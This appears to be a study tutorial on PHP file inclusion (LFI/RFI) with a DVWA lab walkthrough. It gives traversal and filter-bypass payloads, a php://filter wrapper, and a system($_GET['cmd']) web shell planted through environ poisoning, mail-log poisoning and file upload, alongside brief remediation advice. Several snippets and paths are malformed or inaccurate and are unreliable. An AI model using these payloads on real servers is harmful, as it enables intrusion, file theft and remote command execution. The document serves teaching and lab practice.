# Difference between LFI and RFI

Both of them are injection attacks and very easy to prevent. 

**RFI**

RFI allows an attacker to use a script to include a remotely hosted file, such as a external URL, on the web server. RFI occurs when a URI of a file located on a different server is passed to as a parameter to the PHP function "include", "include_once", "require" or "require_once". PHP incorporates the content into the web pages.
If the parameter content is PHP code, the application will execute the file. The damages of RFI go from file display to possibly RCE.

**LFI**

LFI happens when an attacker is able to output local files. The flaw can easily lead to RCE if the attacker includes a file that contains controlled-data, such as web server access logs. The impacts of this flaw range from directory transversal, information disclosure and possibly, RCE.


# What is LFI?

LFI is a vulnerability where the attacker can display file contents already locally saved in the server, but can also lead to code execution (server-side and client-side), sensitive information disclosure and denial of service. If the user input is not sanitized or validated, the attacker can inject a file path (such as ../../../).

**Example:**

```
www.test.com/index.php?file=filename.html
```

**LFI PoC:**

```
www.test.com/index.php?file=../../../../../../etc/passwd
```

However, real file exploitation can be a bit harder:

```
<? php "include/". include($_GET['filename'].".php"); ?>
```

In this case, substitution of **filename** with arbitrary code would not work, since there is **".php"** appended to the filename. 

In order to bypass it, we can use the **null byte terminator** technique, which adds **%00** or **%00jpg** at the end of the query. 


```
www.test.com/index.php?file=../../../../../../etc/passwd%00

or  

www.test.com/index.php?file=../../../../../../etc/passwd%00jpg
```

# Common Files

* /etc/passwd
* /var/log/mail/USER
* /var/log/apache2/access.log
* /proc/self/environ
* /tmp/sess_ID and /var/lib/php5/sess_ID
* /var/log/auth.log
 
If trying all above you still cannot access the server, you can try the following:

```
php://filter/read=convert.base64-encode/resource=FILETOREAD” 
```

This displays the contents of the index.php file encrypted with Base64, but it can be easily decoded with online tools. The attacker can read the content of database names, port numbers, credentials, etc.


# Remediation

* Eliminate or avoid passing user input to URL
* Whitelist of files with an identifier (index number, for example)
* Reject any request that contains a non valid identifier


# File Inclusion on DVWA

**Low Security**

* **RFI**

The payload here will be any website
```
http://host/DVWA-master/vulnerabilities/lfi/?file=http://www.google.com
```

* **LFI**

Takes input without sanitation and filters
View source code
```
$ file = $_GET['page'];
```
If we try:

```
http://host/DVWA-master/vulnerabilities/lfi/?file=../../../../../../etc/passwd
```

We will see a list of users.


**Medium Security**

* **RFI**

If we take a look at the source code, we see that there are some filters:

```
$file = str_replace(array("http://", "https://"), "", $file);
```

This filter is blocking RFI. To bypass it, we can try uppercase letters.

```
http://host/DVWA-master/vulnerabilities/lfi/?file=HTTP://www.google.com
```


* **LFI**

We also see this line of code in the source code:

```
$file = str_replace(array("../", "..\"), "", $file);
```

which means, does not include ../ (linux) and ..\ (windows). However, LFI can still be achieved by:

```
http://host/DVWA-master/vulnerabilities/lfi/?file=..././..././.../robots.txt
```

**High Security**

* **RFI**

Does not work for RFI.

* **LFI**

LFI can be achieved by using a wrapper (///). We can see the following line of code in the SC:

```
filter = if(!fnmatch("file", $file) && file !="include.php")
```

This line means that the filename has to start with "file" or needs to be "include.php".
So, if we try:

```
http://host/DVWA-master/vulnerabilities/lfi/?file=///etc/passwd
```

it should show the users in the system.


# How to evolve a LFI to a RCE

Sometimes, it is possible to get a shell out of LFI, by injecting PHP code inside the server and executing it through LFI.
The techniques present here will be:
* /proc/self/environ file
* SSH logs
* Sending emails
* Uploading files
 


 **The /proc/self/environ file**

The file located under /proc/self/environ holds many environment variables, such as REMOTE_PORT, **HTTP_USER_AGENT**, etc. 


One example of attack is if we change HTTP_USER_AGENT to  

```<?php system($_GET['cmd']);?>```

this line of code tells the website to execute (server side) whatever follows the parameter **cmd**. 

So, if in DVWA we do 

```
http://host/DVWA-master/vulnerabilities/lfi/page=/proc/self/environ&cmd=ls 
```

This will make the server list files.


**Sending Emails**

The ```/var/mail``` directory is where a mail server keeps the emails. Every user has a file under this directory with username being the filename.
For example, ```www-data``` user access his/her emails through  ```/var/log/www-data```.

An attack can send a malicious crafted email to www-data user and then include the log file via the web application. 
If the message is : ```<?php phpinfo(); >``` and we try access the emails from www-data via LFI, we see the message being executed.


Example:
```
http://host/dvwa/vulnerabilities/fi/?page=../../../../var/log/www-data
```
When we try it, the page page is redirected to php info page, indicating the RCE via LFI worked.


**Uploading Files**

If the application has some way to upload files, then we can upload PHP files (or bypass the filters) via LFI vulnerability as long you know the path of the uploaded file. 
Example:


Let's create a file called rce_test.php

```
<?php system($_GET['cmd']); ?>
````

On DVWA, under the File Upload tab, upload rce_test.php. 
DVWA shows you the path of the file we just uploaded.  However, a lot of websites do not show the user the filepath. In this case, we need to brute force through the common directories. 

This is the directory where our file was uploaded.


```
../../hackable/uploads/rce_test.php 
```

Now, under the File Inclusion tab, and also knowing the filepath, all we do is to implement the path and also the parameter for **cmd** (in this case, **cat /etc/passwd/**)


```
http://host/DVWA-master/vulnerabilities/fi/?page=../../hackable/uploads/rce_test.php?cmd=cat /etc/passwd
```


PHP SINK FUNCTION
File Inclusion - DONE
include
require

# Resources
* https://www.getastra.com/blog/cms/your-guide-to-defending-against-lfi-and-rfi-attacks/
* https://www.owasp.org/index.php/Testing_for_Local_File_Inclusion
* http://www.hackingarticles.in/beginner-guide-file-inclusion-attack-lfirfi/
* https://www.owasp.org/index.php/Testing_for_Remote_File_Inclusion
* https://resources.infosecinstitute.com/local-file-inclusion-code-execution/#gref
* https://dzone.com/articles/what-is-local-file-inclusion-lfi
* https://hydrasky.com/network-security/local-file-inclusion-sending-emails-to-remote-code-execution/
* https://www.owasp.org/index.php/Path_Traversal
